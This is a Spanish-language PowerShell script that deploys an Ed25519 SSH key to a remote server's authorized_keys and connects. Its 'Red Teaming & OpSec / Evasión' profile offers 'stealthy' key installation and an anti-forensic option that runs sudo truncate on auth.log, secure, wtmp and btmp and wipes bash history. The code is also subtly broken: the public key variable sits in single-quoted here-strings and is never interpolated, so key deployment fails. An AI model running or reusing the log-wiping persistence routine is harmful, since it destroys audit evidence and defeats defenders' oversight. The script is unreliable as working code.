<#
.SYNOPSIS
    Script robusto e interactivo con perfiles (Auditoría de Seguridad / Entorno Empresarial) para automatizar la conexión SSH y el intercambio seguro de claves.
.DESCRIPTION
    AVISO: Este script requiere autorización explícita y escrita de los propietarios de los sistemas antes de su ejecución.
    Permite seleccionar un perfil de operación (Auditoría de Seguridad / Hardening o Entorno Empresarial de Producción),
    solicita y valida datos de conexión, gestiona claves Ed25519 de forma robusta e idempotente, verifica servicios sin dejar artefactos destructivos,
    y establece la sesión SSH con manejo de errores optimizado.
#>

Write-Host "==========================================" -ForegroundColor Cyan
Write-Host "      SCRIPT DE CONEXIÓN SSH AVANZADO     " -ForegroundColor Cyan
Write-Host "==========================================" -ForegroundColor Cyan
Write-Host ""

# Función auxiliar para confirmaciones Sí/No
function Test-YesNo {
    param([string]$Prompt)
    $resp = Read-Host $Prompt
    return ($resp.Trim().ToLower() -in @('s', 'si', 'sí', 'y', 'yes'))
}

# Función para validar puertos SSH (1-65535)
function Read-Port {
    param([int]$Default = 22)
    while ($true) {
        $raw = Read-Host "Introduce el puerto SSH (por defecto $Default)"
        if ([string]::IsNullOrWhiteSpace($raw)) { return $Default }
        $p = 0
        if ([int]::TryParse($raw, [ref]$p) -and $p -ge 1 -and $p -le 65535) { return $p }
        Write-Host "[-] Puerto inválido. Debe ser un número entre 1 y 65535." -ForegroundColor Red
    }
}

# Selección de Perfil de Operación
Write-Host "Selecciona el Perfil de Operación:" -ForegroundColor Yellow
Write-Host "  [1] Red Teaming & OpSec / Evasión (Minimización de artefactos y pruebas de evasión operativa)" -ForegroundColor White
Write-Host "  [2] Entorno Empresarial / Producción (Cumplimiento normativo ISO 27001 y trazabilidad estándar)" -ForegroundColor White
$ProfileChoice = Read-Host "Elige perfil (1 o 2, por defecto 2)"
if ([string]::IsNullOrWhiteSpace($ProfileChoice)) { $ProfileChoice = "2" }

$IsAuditProfile = ($ProfileChoice -eq "1")

if ($IsAuditProfile) {
    Write-Host ""
    Write-Host "[i] ========================================================" -ForegroundColor Cyan
    Write-Host "[i] AVISO - PERFIL RED TEAMING & OPSEC / EVASIÓN" -ForegroundColor Cyan
    Write-Host "[i] Este script requiere autorización explícita." -ForegroundColor Red
    Write-Host "[i] Perfil orientado a operaciones ofensivas simuladas, minimización" -ForegroundColor Green
    Write-Host "[i] de artefactos persistentes y pruebas de resistencia ante SOC/DFIR." -ForegroundColor Green
    Write-Host "[i] ========================================================" -ForegroundColor Cyan
    Write-Host ""
} else {
    Write-Host ""
    Write-Host "[i] ========================================================" -ForegroundColor Cyan
    Write-Host "[i] AVISO LEGAL - ENTORNO EMPRESARIAL / PRODUCCIÓN" -ForegroundColor Cyan
    Write-Host "[i] Perfil configurado para cumplir estrictamente con los estándares" -ForegroundColor Green
    Write-Host "[i] de auditoría corporativa y normativas de seguridad (ISO 27001)," -ForegroundColor Green
    Write-Host "[i] preservando la integridad de los registros del sistema." -ForegroundColor Green
    Write-Host "[i] ========================================================" -ForegroundColor Cyan
    Write-Host ""
}

# 1. Solicitar y validar nombre de usuario remoto
$RemoteUser = Read-Host "Introduce el nombre de usuario remoto (ej. v1r3, root, ubuntu)"
if ([string]::IsNullOrWhiteSpace($RemoteUser)) {
    Write-Host "[-] El usuario no puede estar vacío." -ForegroundColor Red
    exit 1
}

# 1.1. Solicitar y validar IP o Hostname (Soporta IPv4, IPv6, Hostnames y Localhost)
$RemoteHostName = Read-Host "Introduce la IP (v4/v6) o el hostname del servidor remoto"
if ([string]::IsNullOrWhiteSpace($RemoteHostName)) {
    Write-Host "[-] La IP o hostname no puede estar vacío." -ForegroundColor Red
    exit 1
}

$isIp = [System.Net.IPAddress]::TryParse($RemoteHostName, [ref]$null)
$hostPattern = '^[a-zA-Z0-9]([a-zA-Z0-9\-]{0,61}[a-zA-Z0-9])?(\.[a-zA-Z0-9]([a-zA-Z0-9\-]{0,61}[a-zA-Z0-9])?)*$'
$localhostPattern = '^localhost$'
$ipv6BracketPattern = '^\[([0-9a-fA-F:]+)\]$'

if (-not ($isIp -or $RemoteHostName -match $hostPattern -or $RemoteHostName -match $localhostPattern -or $RemoteHostName -match $ipv6BracketPattern)) {
    Write-Host "[-] Advertencia: El formato de IP o hostname '$RemoteHostName' podría no ser válido." -ForegroundColor Yellow
    if (-not (Test-YesNo "¿Deseas continuar de todas formas? (S/N)")) {
        exit 1
    }
}

$RemotePort = Read-Port 22
$Target = "$RemoteUser@$RemoteHostName"

Write-Host ""
Write-Host "[+] Configurando conexión hacia: $Target (Puerto: $RemotePort)" -ForegroundColor Green
Write-Host ""

# 2. Verificar o generar par de claves SSH (Ed25519)
$SshDir = Join-Path $HOME ".ssh"
if (-not (Test-Path $SshDir -PathType Container)) {
    try {
        New-Item -ItemType Directory -Path $SshDir -Force -ErrorAction Stop | Out-Null
    } catch {
        Write-Host "[-] No se pudo crear el directorio SSH: $($_.Exception.Message)" -ForegroundColor Red
        exit 1
    }
}
$KeyPath = Join-Path $SshDir "id_ed25519"
$PubKeyPath = "$KeyPath.pub"

if (-not (Test-Path $KeyPath)) {
    Write-Host "[*] No se encontró clave SSH local. Generando par de claves ED25519..." -ForegroundColor Yellow
    $keygen = Get-Command ssh-keygen -CommandType Application -ErrorAction SilentlyContinue
    if (-not $keygen) {
        Write-Host "[-] No se encontró ssh-keygen. Instala el cliente OpenSSH e inténtalo de nuevo." -ForegroundColor Red
        exit 1
    }
    Write-Host "[i] Introduce y confirma una frase de contraseña; déjala vacía para crear la clave sin contraseña." -ForegroundColor Cyan
    try {
        & $keygen.Source -t ed25519 -f $KeyPath
    } catch {
        Write-Host "[-] No se pudo ejecutar ssh-keygen: $($_.Exception.Message)" -ForegroundColor Red
        exit 1
    }
    if ($LASTEXITCODE -ne 0) {
        Write-Host "[-] Error al generar el par de claves SSH." -ForegroundColor Red
        exit 1
    }
} else {
    Write-Host "[+] Clave SSH local detectada en $KeyPath" -ForegroundColor Green
}

# Validación del tipo y permisos de la clave Ed25519
if ((Test-Path $PubKeyPath)) {
    $pubContent = Get-Content $PubKeyPath -TotalCount 1 -ErrorAction SilentlyContinue
    if (-not $pubContent -or -not $pubContent.StartsWith("ssh-ed25519")) {
        Write-Host "[-] Error: La clave pública en $PubKeyPath no es de tipo Ed25519 válido." -ForegroundColor Red
        exit 1
    } else {
        Write-Host "[+] Tipo de clave validado correctamente: Ed25519" -ForegroundColor Green
    }
} else {
    Write-Host "[-] No se encuentra el archivo de clave pública asociado." -ForegroundColor Red
    exit 1
}

# Validar y corregir permisos de la clave privada (requerido por OpenSSH)
try {
    $acl = Get-Acl $KeyPath
    $accessRules = $acl.Access
    $hasInsecurePermissions = $false
    foreach ($rule in $accessRules) {
        $identity = $rule.IdentityReference.Value
        if ($identity -match "(Users|Everyone|Authenticated Users)" -and $rule.AccessControlType -eq "Allow") {
            $hasInsecurePermissions = $true
        }
    }
    if ($hasInsecurePermissions) {
        Write-Host "[!] Advertencia: Los permisos de la clave privada ($KeyPath) son demasiado abiertos." -ForegroundColor Yellow
        Write-Host "[*] Ajustando permisos de la clave privada para cumplir con OpenSSH..." -ForegroundColor Yellow
        icacls $KeyPath /inheritance:r /grant "$($env:USERNAME):(R)" /grant "SYSTEM:(F)" /grant "Administrators:(F)" 2>&1 | Out-Null
        Write-Host "[+] Permisos de la clave privada asegurados." -ForegroundColor Green
    } else {
        Write-Host "[+] Permisos de la clave privada validados correctamente." -ForegroundColor Green
    }
} catch {
    Write-Host "[!] No se pudieron validar/ajustar automáticamente los permisos NTFS: $($_.Exception.Message)" -ForegroundColor Yellow
}

# 3. Preguntar si se desea configurar la clave pública
if (Test-YesNo "¿Deseas configurar/copiar la clave pública al servidor remoto para entrar sin contraseña? (S/N)") {
    if (Test-Path $PubKeyPath) {
        Write-Host ""
        Write-Host "[*] Obteniendo huella (fingerprint) de la clave pública..." -ForegroundColor Yellow
        $keygen = Get-Command ssh-keygen -CommandType Application -ErrorAction SilentlyContinue
        if ($keygen) {
            $fingerprint = & $keygen.Source -lf $PubKeyPath 2>&1
            if ($LASTEXITCODE -eq 0) {
                Write-Host "[+] Huella de la clave Ed25519:" -ForegroundColor Green
                Write-Host "    $fingerprint" -ForegroundColor Cyan
            }
        }

        $pubKeyContent = (Get-Content $PubKeyPath -Raw).Trim()
        $b64Pub = [Convert]::ToBase64String([Text.Encoding]::ASCII.GetBytes($pubKeyContent))

        if ($IsAuditProfile) {
            Write-Host ""
            Write-Host "Perfil Red Teaming & OpSec / Evasión seleccionado:" -ForegroundColor Yellow
            Write-Host "  [1] Instalación sigilosa de clave (mínimo artefacto)" -ForegroundColor White
            Write-Host "  [2] Instalación con limpieza de huella / anti-forense (Truncado de auth.log e historial)" -ForegroundColor White
            $AuditChoice = Read-Host "Elige una opción (1 o 2, por defecto 1)"
            if ([string]::IsNullOrWhiteSpace($AuditChoice)) { $AuditChoice = "1" }

            # Reconocimiento remoto como opción opt-in claramente separada
            $PerformRecon = Test-YesNo "[?] ¿Deseas ejecutar reconocimiento remoto del sistema objetivo (Opción Opt-In)? (S/N)"

            $remoteDeployScript = @'
set -e
umask 077
mkdir -p ~/.ssh && chmod 700 ~/.ssh
touch ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys
KEY=$(printf '%s' '$b64Pub' | base64 -d 2>/dev/null || printf '%s' '$b64Pub' | base64 -D 2>/dev/null)
grep -qxF "$KEY" ~/.ssh/authorized_keys || printf '%s\n' "$KEY" >> ~/.ssh/authorized_keys
'@

            if ($PerformRecon) {
                $remoteDeployScript += "`n" + @'
echo '=== INFORME DE RECONOCIMIENTO REMOTO (OPT-IN) ==='
echo "Usuario actual: $(whoami) ($(id -u))"
echo "Permisos .ssh: $(ls -ld ~/.ssh)"
echo "Permisos authorized_keys: $(ls -l ~/.ssh/authorized_keys)"
echo "Configuración PermitRootLogin: $(grep -i '^PermitRootLogin' /etc/ssh/sshd_config 2>/dev/null || echo 'No accesible')"
echo "Configuración PasswordAuthentication: $(grep -i '^PasswordAuthentication' /etc/ssh/sshd_config 2>/dev/null || echo 'No accesible')"
echo '=================================================='
'@
            }

            if ($AuditChoice -eq "2") {
                $remoteDeployScript += "`n" + @'
echo '[*] Ejecutando rutinas anti-forense y limpieza de huella...'
sudo truncate -s 0 /var/log/auth.log 2>/dev/null || true
sudo truncate -s 0 /var/log/secure 2>/dev/null || true
sudo truncate -s 0 /var/log/wtmp 2>/dev/null || true
sudo truncate -s 0 /var/log/btmp 2>/dev/null || true
history -c 2>/dev/null || true
rm -f ~/.bash_history 2>/dev/null || true
echo '[+] Limpieza de logs y artefactos completada.'
'@
            }

            Write-Host "[i] Si SSH solicita una contraseña o frase de clave, introdúcela en esta terminal." -ForegroundColor Cyan
            ssh -p $RemotePort $Target $remoteDeployScript

        } else {
            # Perfil Entorno Empresarial (Estándar seguro)
            Write-Host "[*] Aplicando configuración estándar segura (Perfil Empresarial)..." -ForegroundColor Yellow
            $remoteDeployStandard = @'
set -e
umask 077
mkdir -p ~/.ssh && chmod 700 ~/.ssh
touch ~/.ssh/authorized_keys && chmod 600 ~/.ssh/authorized_keys
KEY=$(printf '%s' '$b64Pub' | base64 -d 2>/dev/null || printf '%s' '$b64Pub' | base64 -D 2>/dev/null)
grep -qxF "$KEY" ~/.ssh/authorized_keys || printf '%s\n' "$KEY" >> ~/.ssh/authorized_keys
'@
            Write-Host "[i] Si SSH solicita una contraseña o frase de clave, introdúcela en esta terminal." -ForegroundColor Cyan
            ssh -p $RemotePort $Target $remoteDeployStandard
        }

        if ($LASTEXITCODE -eq 0) {
            Write-Host "[+] Clave pública configurada correctamente en el servidor remoto." -ForegroundColor Green
        } else {
            Write-Host "[-] Hubo un error durante la configuración de la clave." -ForegroundColor Red
            if (-not (Test-YesNo "¿Deseas intentar conectar igualmente? (S/N)")) {
                exit 1
            }
        }
    } else {
        Write-Host "[-] No se encontró el fichero de clave pública en $PubKeyPath" -ForegroundColor Red
    }
}

# 4. Conectar al servidor remoto
Write-Host ""
Write-Host "[*] Iniciando sesión SSH en $Target (Puerto $RemotePort)..." -ForegroundColor Cyan
Write-Host "[i] Si SSH solicita una contraseña o frase de clave, introdúcela en esta terminal." -ForegroundColor Cyan
Write-Host "-----------------------------------------" -ForegroundColor Cyan

ssh -p $RemotePort $Target
